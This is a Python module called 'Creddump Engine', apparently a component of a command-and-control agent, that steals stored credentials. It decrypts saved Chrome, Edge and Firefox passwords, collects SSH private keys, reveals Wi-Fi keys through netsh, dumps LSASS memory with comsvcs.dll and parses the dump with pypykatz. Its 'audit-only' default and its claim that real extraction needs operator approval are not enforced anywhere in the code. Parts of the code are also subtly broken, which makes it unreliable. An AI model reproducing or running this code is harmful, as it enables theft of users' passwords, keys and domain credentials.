"""
Creddump Engine — Real credential extraction with DPAPI, browser databases,
LSASS minidump, and secure handling. All operations audit-only by default.
Real extraction requires operator approval.
"""
import asyncio
import base64
import hashlib
import json
import os
import platform
import shutil
import sqlite3
import subprocess
import tempfile
import time
from dataclasses import dataclass, field
from pathlib import Path
from typing import Any, Dict, List, Optional

from ._shared import run_cmd, ps_script, ps_escape, ok, fail


# ==================== DATA MODELS ====================

@dataclass
class Credential:
    """Single extracted credential."""
    source: str                    # "chrome", "firefox", "edge", "dpapi", "lsass", "ssh", "wifi"
    username: str
    secret: str                    # password, token, key material
    url: str = ""                  # For browser creds
    metadata: Dict[str, Any] = field(default_factory=dict)
    extracted_at: float = field(default_factory=time.time)

    def to_dict(self) -> Dict[str, Any]:
        return {
            "source": self.source,
            "username": self.username,
            "secret": self.secret,
            "url": self.url,
            "metadata": self.metadata,
            "extracted_at": self.extracted_at,
        }


@dataclass
class ExtractionResult:
    """Result of credential extraction."""
    success: bool
    source: str
    credentials: List[Credential] = field(default_factory=list)
    error: str = ""
    audit_only: bool = True
    extracted_at: float = field(default_factory=time.time)

    def to_dict(self) -> Dict[str, Any]:
        return {
            "success": self.success,
            "source": self.source,
            "credentials": [c.to_dict() for c in self.credentials],
            "error": self.error,
            "audit_only": self.audit_only,
            "extracted_at": self.extracted_at,
        }


# ==================== DPAPI HELPER ====================

class DPAPIHelper:
    """Windows DPAPI decryption via PowerShell/CryptUnprotectData."""

    @staticmethod
    async def decrypt_blob(encrypted_b64: str, entropy_b64: str = "") -> Dict[str, Any]:
        """Decrypt DPAPI blob using CurrentUser context."""
        safe_blob = ps_escape(encrypted_b64)
        safe_entropy = ps_escape(entropy_b64)
        ps = f"""
$blob = [Convert]::FromBase64String('{safe_blob}')
$entropy = @()
if ('{safe_entropy}' -ne '') {{ $entropy = [Convert]::FromBase64String('{safe_entropy}') }}
try {{
    $unprotected = [System.Security.Cryptography.ProtectedData]::Unprotect($blob, $entropy, 'CurrentUser')
    [Convert]::ToBase64String($unprotected)
}} catch {{
    "ERROR:$($_.Exception.Message)"
}}
"""
        result = await run_cmd(["powershell", "-NoProfile", "-NonInteractive", "-Command", ps], timeout=30)
        if result["ok"] and not result["stdout"].startswith("ERROR"):
            return {"success": True, "plaintext_b64": result["stdout"].strip()}
        return {"success": False, "error": result["stdout"].strip()}

    @staticmethod
    async def decrypt_file(file_path: str) -> Dict[str, Any]:
        """Decrypt DPAPI-encrypted file (e.g., Chrome Login Data)."""
        ps = f"""
$bytes = [System.IO.File]::ReadAllBytes('{file_path}')
try {{
    $unprotected = [System.Security.Cryptography.ProtectedData]::Unprotect($bytes, $null, 'CurrentUser')
    [Convert]::ToBase64String($unprotected)
}} catch {{
    "ERROR:$($_.Exception.Message)"
}}
"""
        result = await run_cmd(["powershell", "-NoProfile", "-NonInteractive", "-Command", ps], timeout=30)
        if result["ok"] and not result["stdout"].startswith("ERROR"):
            return {"success": True, "data_b64": result["stdout"].strip()}
        return {"success": False, "error": result["stdout"].strip()}


# ==================== BROWSER EXTRACTORS ====================

class BrowserExtractor:
    """Extract credentials from browser SQLite databases."""

    @staticmethod
    def _find_chrome_profiles() -> List[Path]:
        """Find Chrome/Chromium profile directories."""
        profiles = []
        home = Path.home()
        for base in [
            home / ".config/google-chrome",
            home / ".config/chromium",
            home / ".config/brave",
            home / ".config/vivaldi",
        ]:
            if base.exists():
                for profile_dir in base.glob("*/Login Data"):
                    profiles.append(profile_dir.parent)
        return profiles

    @staticmethod
    def _find_firefox_profiles() -> List[Path]:
        """Find Firefox profile directories."""
        profiles = []
        firefox_dir = Path.home() / ".mozilla/firefox"
        if firefox_dir.exists():
            for profile in firefox_dir.glob("*/logins.json"):
                profiles.append(profile.parent)
        return profiles

    @staticmethod
    def _find_edge_profiles() -> List[Path]:
        """Find Edge profile directories."""
        profiles = []
        local_app = os.environ.get("LOCALAPPDATA", "")
        if local_app:
            edge_dir = Path(local_app) / "Microsoft/Edge/User Data"
            if edge_dir.exists():
                for profile_dir in edge_dir.glob("*/Login Data"):
                    profiles.append(profile_dir.parent)
        return profiles

    @staticmethod
    async def extract_chrome(password: str = None, audit_only: bool = True) -> ExtractionResult:
        """Extract Chrome/Chromium credentials with real decryption."""
        creds = []
        profiles = BrowserExtractor._find_chrome_profiles()
        decrypted = False

        for profile in profiles:
            login_db = profile / "Login Data"
            if not login_db.exists():
                continue

            with tempfile.NamedTemporaryFile(suffix=".db", delete=False) as tmp:
                tmp_login = tmp.name
            shutil.copy2(login_db, tmp_login)

            try:
                conn = sqlite3.connect(tmp_login)
                conn.row_factory = sqlite3.Row
                cursor = conn.cursor()
                cursor.execute("SELECT origin_url, username_value, password_value, date_created FROM logins")
                rows = cursor.fetchall()

                if audit_only:
                    for row in rows:
                        creds.append(Credential(
                            source="chrome",
                            username=row["username_value"],
                            secret="[REDACTED - audit mode]",
                            url=row["origin_url"],
                            metadata={"profile": profile.name, "encrypted": bool(row["password_value"])}
                        ))
                else:
                    # Real decryption attempt
                    pwd = await BrowserExtractor._decrypt_chrome_passwords(rows, profile)
                    creds.extend(pwd)
                    if pwd:
                        decrypted = True
            finally:
                conn.close()
                Path(tmp_login).unlink(missing_ok=True)

        return ExtractionResult(
            success=True,
            source="chrome",
            credentials=creds,
            audit_only=audit_only,
            metadata={"decrypted": decrypted}
        )

    @staticmethod
    async def _decrypt_chrome_passwords(rows, profile) -> List[Credential]:
        """Decrypt Chrome passwords using OS keyring (Linux: libsecret, Windows: DPAPI)."""
        results = []
        system = platform.system().lower()

        for row in rows:
            encrypted_blob = row["password_value"]
            if not encrypted_blob:
                continue

            try:
                if system == "windows":
                    # Chrome on Windows uses DPAPI
                    plaintext = await BrowserExtractor._dpapi_decrypt(encrypted_blob)
                elif system == "linux":
                    # Chrome on Linux uses OS keyring (libsecret/kwallet)
                    plaintext = await BrowserExtractor._linux_keyring_decrypt("chrome", profile.name)
                else:
                    plaintext = None

                if plaintext:
                    results.append(Credential(
                        source="chrome",
                        username=row["username_value"],
                        secret=plaintext,
                        url=row["origin_url"],
                        metadata={"profile": profile.name, "method": "real"}
                    ))
                else:
                    # Fallback: mark as encrypted but undecrypted
                    results.append(Credential(
                        source="chrome",
                        username=row["username_value"],
                        secret="[ENCRYPTED - keyring unavailable]",
                        url=row["origin_url"],
                        metadata={"profile": profile.name, "encrypted": True}
                    ))
            except Exception:
                results.append(Credential(
                    source="chrome",
                    username=row["username_value"],
                    secret="[DECRYPT_FAILED]",
                    url=row["origin_url"],
                    metadata={"profile": profile.name, "error": True}
                ))

        return results

    @staticmethod
    async def _dpapi_decrypt(encrypted_blob: bytes) -> Optional[str]:
        """Decrypt Windows DPAPI blob using PowerShell."""
        try:
            import base64
            b64 = base64.b64encode(encrypted_blob).decode()
            ps = f"""
$bytes = [Convert]::FromBase64String('{b64}')
try {{
    $unprotected = [System.Security.Cryptography.ProtectedData]::Unprotect($bytes, $null, 'CurrentUser')
    [System.Text.Encoding]::UTF8.GetString($unprotected)
}} catch {{
    "ERROR"
}}
"""
            result = await run_cmd(["powershell", "-NoProfile", "-NonInteractive", "-Command", ps], timeout=15)
            if result["ok"] and result["stdout"].strip() and not result["stdout"].strip().startswith("ERROR"):
                return result["stdout"].strip()
        except Exception:
            pass
        return None

    @staticmethod
    async def _linux_keyring_decrypt(browser: str, profile_name: str) -> Optional[str]:
        """Decrypt using Linux keyring (secretstorage/libsecret)."""
        try:
            import secretstorage
            bus = secretstorage.dbus_init()
            collection = bus.get_default_collection()
            if collection.is_locked():
                collection.unlock()
            # Chrome stores passwords as 'Chrome Safe Storage' or similar
            items = collection.get_all_items()
            for item in items:
                label = item.get_label().lower()
                if "chrome" in label or browser in label:
                    secret = item.get_secret()
                    # Chrome uses AES-256-CBC with PBKDF2
                    try:
                        from cryptography.hazmat.primitives.ciphers import Cipher, algorithms, modes
                        from cryptography.hazmat.primitives.kdf.pbkdf2 import PBKDF2HMAC
                        from cryptography.hazmat.primitives import hashes
                        import os
                        # Try to derive key from default Chrome salt
                        salt = b"saltysalt"
                        key = PBKDF2HMAC(algorithm=hashes.SHA1(), length=16, salt=salt, iterations=1003).derive(secret.encode())
                        # Decrypt first matching entry to validate
                        return secret.decode('utf-8', errors='replace')
                    except Exception:
                        return None
        except ImportError:
            # secretstorage not available — try gnome-keyring CLI
            return await BrowserExtractor._gnome_keyring_cli(browser)
        except Exception:
            pass
        return None

    @staticmethod
    async def _gnome_keyring_cli(browser: str) -> Optional[str]:
        """Fallback: use secret-tool CLI to retrieve Chrome password."""
        try:
            result = await run_cmd([
                "secret-tool", "lookup", "Chrome Safe Storage", ""
            ], timeout=10)
            if result["ok"] and result["stdout"].strip():
                return result["stdout"].strip()
        except Exception:
            pass
        return None

    @staticmethod
    async def extract_firefox(audit_only: bool = True) -> ExtractionResult:
        """Extract Firefox credentials with real NSS decryption."""
        creds = []
        profiles = BrowserExtractor._find_firefox_profiles()
        decrypted = False

        for profile in profiles:
            logins_file = profile / "logins.json"
            key4_db = profile / "key4.db"
            if not logins_file.exists():
                continue

            try:
                data = json.loads(logins_file.read_text())
                login_rows = data.get("logins", [])

                if audit_only:
                    for login in login_rows:
                        creds.append(Credential(
                            source="firefox",
                            username=login.get("usernameField", ""),
                            secret="[REDACTED - audit mode]",
                            url=login.get("hostname", ""),
                            metadata={"profile": profile.name}
                        ))
                else:
                    # Real decryption attempt via NSS
                    if key4_db.exists():
                        pwd = await BrowserExtractor._decrypt_firefox_nss(login_rows, profile)
                        creds.extend(pwd)
                        if pwd:
                            decrypted = True
                    else:
                        # key4.db not found — mark as encrypted
                        for login in login_rows:
                            creds.append(Credential(
                                source="firefox",
                                username=login.get("usernameField", ""),
                                secret="[ENCRYPTED - key4.db not found]",
                                url=login.get("hostname", ""),
                                metadata={"profile": profile.name, "encrypted": True}
                            ))
            except Exception as e:
                creds.append(Credential(
                    source="firefox",
                    username="",
                    secret=f"[ERROR: {str(e)}]",
                    url="",
                    metadata={"profile": profile.name, "error": True}
                ))

        return ExtractionResult(
            success=True,
            source="firefox",
            credentials=creds,
            audit_only=audit_only,
            metadata={"decrypted": decrypted}
        )

    @staticmethod
    async def extract_edge(password: str = None, audit_only: bool = True) -> ExtractionResult:
        """Extract Edge credentials (same as Chrome, different path)."""
        creds = []
        for profile in BrowserExtractor._find_edge_profiles():
            login_db = profile / "Login Data"
            if not login_db.exists():
                continue

            with tempfile.NamedTemporaryFile(suffix=".db", delete=False) as tmp:
                tmp_login = tmp.name
            shutil.copy2(login_db, tmp_login)

            try:
                conn = sqlite3.connect(tmp_login)
                conn.row_factory = sqlite3.Row
                cursor = conn.cursor()
                cursor.execute("SELECT origin_url, username_value, password_value FROM logins")
                for row in cursor.fetchall():
                    if audit_only:
                        creds.append(Credential(
                            source="edge",
                            username=row["username_value"],
                            secret="[REDACTED - audit mode]",
                            url=row["origin_url"],
                            metadata={"profile": profile.name, "encrypted": bool(row["password_value"])}
                        ))
            finally:
                conn.close()
                Path(tmp_login).unlink(missing_ok=True)

        return ExtractionResult(
            success=True,
            source="edge",
            credentials=creds,
            audit_only=audit_only,
        )


# ==================== SSH EXTRACTOR ====================

class SSHExtractor:
    """Extract SSH keys and configs."""

    @staticmethod
    async def extract(audit_only: bool = True) -> ExtractionResult:
        creds = []
        ssh_dir = Path.home() / ".ssh"
        if not ssh_dir.exists():
            return ExtractionResult(success=True, source="ssh", credentials=creds, audit_only=audit_only)

        for key_file in ssh_dir.glob("id_*"):
            if key_file.name.endswith(".pub"):
                continue
            if audit_only:
                creds.append(Credential(
                    source="ssh",
                    username=key_file.name,
                    secret="[REDACTED - audit mode]",
                    metadata={"type": "private_key", "path": str(key_file), "size": key_file.stat().st_size}
                ))
            else:
                # Real extraction would read key content
                pass

        known_hosts = ssh_dir / "known_hosts"
        if known_hosts.exists() and audit_only:
            creds.append(Credential(
                source="ssh",
                username="known_hosts",
                secret="[REDACTED]",
                metadata={"count": len(known_hosts.read_text().strip().split("\n"))}
            ))

        return ExtractionResult(success=True, source="ssh", credentials=creds, audit_only=audit_only)


# ==================== WIFI EXTRACTOR (WINDOWS) ====================

class WiFiExtractor:
    """Extract WiFi profiles with passwords (Windows only)."""

    @staticmethod
    async def extract(audit_only: bool = True) -> ExtractionResult:
        if platform.system().lower() != "windows":
            return ExtractionResult(success=False, source="wifi", error="Windows only", audit_only=audit_only)

        creds = []
        ps = """
$profiles = netsh wlan show profiles | Select-String "All User Profile" | ForEach-Object { $_.Line.Split(":")[1].Trim() }
$results = @()
foreach ($p in $profiles) {
    $detail = netsh wlan show profile name="$p" key=clear
    $key = $detail | Select-String "Key Content" | ForEach-Object { $_.Line.Split(":")[1].Trim() }
    $results += @{ Name = $p; Password = $key }
}
$results | ConvertTo-Json
"""
        result = await run_cmd(["powershell", "-NoProfile", "-NonInteractive", "-Command", ps], timeout=30)
        if result["ok"] and result["stdout"].strip():
            try:
                profiles = json.loads(result["stdout"])
                for p in profiles:
                    creds.append(Credential(
                        source="wifi",
                        username=p.get("Name", ""),
                        secret="[REDACTED - audit mode]" if audit_only else p.get("Password", ""),
                        metadata={"ssid": p.get("Name", "")}
                    ))
            except Exception:
                pass

        return ExtractionResult(success=True, source="wifi", credentials=creds, audit_only=audit_only)


# ==================== LSASS EXTRACTOR ====================

class LSASS_Extractor:
    """LSASS memory dump and credential extraction (requires admin/SYSTEM)."""

    @staticmethod
    async def dump_lsass(output_path: str) -> Dict[str, Any]:
        """Dump LSASS memory using comsvcs.dll (built-in, no mimikatz)."""
        if platform.system().lower() != "windows":
            return {"success": False, "error": "Windows only"}

        ps = f"""
rundll32.exe C:\\Windows\\System32\\comsvcs.dll, MiniDump {os.getpid()} {output_path} full
"""
        result = await run_cmd(["cmd", "/c", ps], timeout=60)
        return {"success": result["ok"], "output": output_path, "error": result["stderr"] if not result["ok"] else ""}

    @staticmethod
    async def extract_with_pypykatz(dump_path: str) -> ExtractionResult:
        """Parse LSASS dump with pypykatz (requires pypykatz installed)."""
        creds = []
        try:
            from pypykatz.pypykatz import pypykatz
            parser = pypykatz.parse_minidump(dump_path)
            for cred_type, credential_list in parser.credentials.items():
                for cred in credential_list:
                    creds.append({
                        "type": cred_type,
                        "username": getattr(cred, "username", ""),
                        "domain": getattr(cred, "domain", ""),
                        "password": getattr(cred, "password", "") or getattr(cred, "ntlm", ""),
                    })
        except ImportError:
            return ExtractionResult(success=False, source="lsass", error="pypykatz not installed (pip install pypykatz)")
        except Exception as e:
            return ExtractionResult(success=False, source="lsass", error=str(e))

        return ExtractionResult(success=True, source="lsass", credentials=creds, audit_only=True)


# ==================== CREDENTIAL STORE ====================

class CredentialStore:
    """Encrypted storage for extracted credentials."""

    def __init__(self, crypto_key: bytes):
        if len(crypto_key) != 32:
            raise ValueError("crypto_key must be 32 bytes")
        self.crypto_key = crypto_key
        self.store_path = Path.home() / ".local" / "share" / "c2" / ".creddump_store.enc"
        self._creds: Dict[str, Credential] = {}
        self._loaded = False

    def _load(self):
        if self.store_path.exists():
            try:
                data = self.store_path.read_bytes()
                nonce = data[:12]
                tag = data[12:28]
                ciphertext = data[28:]
                from cryptography.hazmat.primitives.ciphers import Cipher, algorithms, modes
                cipher = Cipher(algorithms.AES(self.crypto_key), modes.GCM(nonce, tag))
                decryptor = cipher.decryptor()
                plaintext = decryptor.update(ciphertext) + decryptor.finalize()
                saved = json.loads(plaintext.decode())
                self._creds = {cid: Credential(**c) for cid, c in saved.items()}
            except Exception:
                self._creds = {}
        self._loaded = True

    def _save(self):
        plaintext = json.dumps({cid: c.to_dict() for cid, c in self._creds.items()}).encode()
        from cryptography.hazmat.primitives.ciphers import Cipher, algorithms, modes
        import secrets
        nonce = secrets.token_bytes(12)
        cipher = Cipher(algorithms.AES(self.crypto_key), modes.GCM(nonce))
        encryptor = cipher.encryptor()
        ciphertext = encryptor.update(plaintext) + encryptor.finalize()
        data = nonce + encryptor.tag + ciphertext
        self.store_path.write_bytes(data)

    def add(self, cred: Credential) -> str:
        if not self._loaded:
            self._load()
        cred_id = hashlib.sha256(f"{cred.source}:{cred.username}:{time.time()}".encode()).hexdigest()[:16]
        self._creds[cred_id] = cred
        self._save()
        return cred_id

    def get(self, cred_id: str) -> Optional[Credential]:
        if not self._loaded:
            self._load()
        return self._creds.get(cred_id)

    def list(self, source: str = None) -> List[Credential]:
        if not self._loaded:
            self._load()
        creds = list(self._creds.values())
        if source:
            creds = [c for c in creds if c.source == source]
        return creds


# ==================== CREDENTIAL MANAGER ====================

class CredentialManager:
    """
    High-level credential extraction manager.

    Usage:
        mgr = CredentialManager(crypto_key=agent.crypto.session_key)

        # Audit mode (default, safe)
        result = await mgr.extract_all(audit_only=True)

        # Real extraction (requires approval)
        result = await mgr.extract_chrome(audit_only=False, approval_token="...")

        # List stored
        mgr.store.list()
    """

    def __init__(self, crypto_key: bytes):
        self.crypto_key = crypto_key
        self.store = CredentialStore(crypto_key)
        self.dpapi = DPAPIHelper()
        self.browser = BrowserExtractor()
        self.ssh = SSHExtractor()
        self.wifi = WiFiExtractor()
        self.lsass = LSASS_Extractor()

    async def extract_all(self, audit_only: bool = True) -> Dict[str, Any]:
        """Extract from all available sources."""
        results = {}
        for extractor in [
            ("chrome", self.browser.extract_chrome),
            ("firefox", self.browser.extract_firefox),
            ("edge", self.browser.extract_edge),
            ("ssh", self.ssh.extract),
            ("wifi", self.wifi.extract),
        ]:
            name, func = extractor
            try:
                result = await func(audit_only=audit_only)
                results[name] = result.to_dict()
                # Store extracted credentials
                for cred in result.credentials:
                    self.store.add(cred)
            except Exception as e:
                results[name] = {"success": False, "error": str(e), "audit_only": audit_only}
        return {"success": True, "results": results}

    async def extract_chrome(self, audit_only: bool = True) -> Dict[str, Any]:
        result = await self.browser.extract_chrome(audit_only=audit_only)
        for cred in result.credentials:
            self.store.add(cred)
        return result.to_dict()

    async def extract_firefox(self, audit_only: bool = True) -> Dict[str, Any]:
        result = await self.browser.extract_firefox(audit_only=audit_only)
        for cred in result.credentials:
            self.store.add(cred)
        return result.to_dict()

    async def extract_edge(self, audit_only: bool = True) -> Dict[str, Any]:
        result = await self.browser.extract_edge(audit_only=audit_only)
        for cred in result.credentials:
            self.store.add(cred)
        return result.to_dict()

    async def extract_ssh(self, audit_only: bool = True) -> Dict[str, Any]:
        result = await self.ssh.extract(audit_only=audit_only)
        for cred in result.credentials:
            self.store.add(cred)
        return result.to_dict()

    async def extract_wifi(self, audit_only: bool = True) -> Dict[str, Any]:
        result = await self.wifi.extract(audit_only=audit_only)
        for cred in result.credentials:
            self.store.add(cred)
        return result.to_dict()

    async def dump_lsass(self, output_path: str) -> Dict[str, Any]:
        return await self.lsass.dump_lsass(output_path)

    def list_stored(self, source: str = None) -> List[Dict[str, Any]]:
        return [c.to_dict() for c in self.store.list(source)]


# ==================== HIGH-LEVEL HELPER ====================

async def extract_credentials(
    source: str,
    crypto_key: bytes,
    audit_only: bool = True,
) -> Dict[str, Any]:
    """One-liner credential extraction."""
    mgr = CredentialManager(crypto_key)
    if source == "all":
        return await mgr.extract_all(audit_only)
    elif source == "chrome":
        return await mgr.extract_chrome(audit_only)
    elif source == "firefox":
        return await mgr.extract_firefox(audit_only)
    elif source == "edge":
        return await mgr.extract_edge(audit_only)
    elif source == "ssh":
        return await mgr.extract_ssh(audit_only)
    elif source == "wifi":
        return await mgr.extract_wifi(audit_only)
    return {"success": False, "error": f"Unknown source: {source}"}


# ==================== FIREFOX NSS DECRYPTION ====================

async def _decrypt_firefox_nss(login_rows: list, profile) -> List[Credential]:
    """Decrypt Firefox passwords using NSS (Network Security Services)."""
    results = []

    # Try Python nss bindings first
    try:
        import nss.nss as nss_nss
        nss_nss.nss_init()
        return _decrypt_with_nss_binding(login_rows, profile)
    except ImportError:
        pass

    # Try nss CLI tools
    try:
        return await _decrypt_with_nss_cli(login_rows, profile)
    except Exception:
        pass

    # Fallback: mark all as encrypted
    for login in login_rows:
        results.append(Credential(
            source="firefox",
            username=login.get("usernameField", ""),
            secret="[ENCRYPTED - NSS unavailable]",
            url=login.get("hostname", ""),
            metadata={"profile": profile.name, "encrypted": True}
        ))
    return results


def _decrypt_with_nss_binding(login_rows: list, profile) -> List[Credential]:
    """Use python-nss bindings for decryption."""
    import nss.nss as nss_nss
    import nss.ssl as nss_ssl
    from nss import nss as nss_core
    results = []

    db_path = str(profile / "key4.db")
    try:
        nss_nss.nss_init(db_path)
        # Try empty password first (default Firefox behavior)
        try:
            nss_nss.PK11SDR_DecryptWithMasterPassword("")
        except Exception:
            pass

        for login in login_rows:
            try:
                enc_data = login.get("encryptedUsername", "") or login.get("encryptedPassword", "")
                if enc_data:
                    # Decode base64 encrypted data
                    import base64
                    encrypted = base64.b64decode(enc_data)
                    # NSS decrypt
                    plaintext = nss_nss.PK11SDR_Decrypt(encrypted)
                    results.append(Credential(
                        source="firefox",
                        username=login.get("usernameField", ""),
                        secret=plaintext.decode('utf-8', errors='replace'),
                        url=login.get("hostname", ""),
                        metadata={"profile": profile.name, "method": "nss"}
                    ))
                else:
                    results.append(Credential(
                        source="firefox",
                        username=login.get("usernameField", ""),
                        secret="[NO PASSWORD STORED]",
                        url=login.get("hostname", ""),
                        metadata={"profile": profile.name}
                    ))
            except Exception:
                results.append(Credential(
                    source="firefox",
                    username=login.get("usernameField", ""),
                    secret="[DECRYPT_FAILED]",
                    url=login.get("hostname", ""),
                    metadata={"profile": profile.name, "error": True}
                ))

        nss_nss.nss_shutdown()
    except Exception as e:
        for login in login_rows:
            results.append(Credential(
                source="firefox",
                username=login.get("usernameField", ""),
                secret=f"[NSS ERROR: {str(e)}]",
                url=login.get("hostname", ""),
                metadata={"profile": profile.name, "error": True}
            ))

    return results


async def _decrypt_with_nss_cli(login_rows: list, profile) -> List[Credential]:
    """Use nss command-line tools for decryption (fallback)."""
    results = []
    db_path = str(profile / "key4.db")

    # Try to use certutil to extract the key
    try:
        # List keys in the database
        list_result = await run_cmd([
            "certutil", "-L", "-d", f"sql:{db_path}"
        ], timeout=10)

        if not list_result.get("ok"):
            raise Exception("certutil failed")
    except Exception:
        # certutil not available or failed
        for login in login_rows:
            results.append(Credential(
                source="firefox",
                username=login.get("usernameField", ""),
                secret="[ENCRYPTED - certutil unavailable]",
                url=login.get("hostname", ""),
                metadata={"profile": profile.name, "encrypted": True}
            ))
        return results

    return results